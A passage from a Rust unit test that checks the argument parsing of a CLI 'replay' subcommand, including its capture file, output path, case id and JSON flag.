            "--case-id",
            "replay_case_1",
            "--json",
        ])
        .expect("replay subcommand should parse");
        match replayed.command {
            Some(Commands::Replay {
                capture_file,
                output,
                case_id,
                json,
            }) => {
                assert_eq!(capture_file, PathBuf::from("runs/sample/capture.json"));
                assert_eq!(output, Some(PathBuf::from("runs/replayed")));
                assert_eq!(case_id.as_deref(), Some("replay_case_1"));
                assert!(json);
            }
            other => panic!("unexpected command: {other:?}"),
        }
    }
}
